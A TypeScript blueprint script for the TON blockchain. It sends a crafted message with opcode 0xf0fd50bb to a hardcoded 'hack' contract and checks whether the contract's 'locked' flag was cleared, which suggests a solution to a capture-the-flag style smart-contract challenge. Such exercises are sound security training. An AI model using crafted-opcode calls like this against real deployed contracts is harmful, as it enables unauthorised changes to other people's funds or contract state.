import '@ton/test-utils';
import { Address, beginCell, Contract, ContractProvider, toNano, TupleBuilder } from '@ton/core';
import { NetworkProvider } from '@ton/blueprint';

export async function run(provider: NetworkProvider) {
    const sender = provider.sender();
    if (!sender.address) throw new Error('Sender address is required');

    const hackAddress = Address.parse('EQDYJISCdPsP_KzkQCFWXCHdiLhEHlBrirtM6GkABme3Sa3D');
    const body = beginCell().storeUint(0xf0fd50bb, 32).endCell();
    const result = await sender.send({ value: toNano('0.01'), to: hackAddress, body: body });
    const hackContract = provider.open(HackContract.fromAddress(hackAddress));

    console.log('result', result);
    console.log('is locked?', await hackContract.getLocked());
}

export class HackContract implements Contract {
    static fromAddress(address: Address) {
        return new HackContract(address);
    }

    readonly address: Address;

    private constructor(address: Address) {
        this.address = address;
    }

    async getLocked(provider: ContractProvider) {
        let builder = new TupleBuilder();
        let source = (await provider.get('locked', builder.build())).stack;
        return source.readBoolean();
    }
}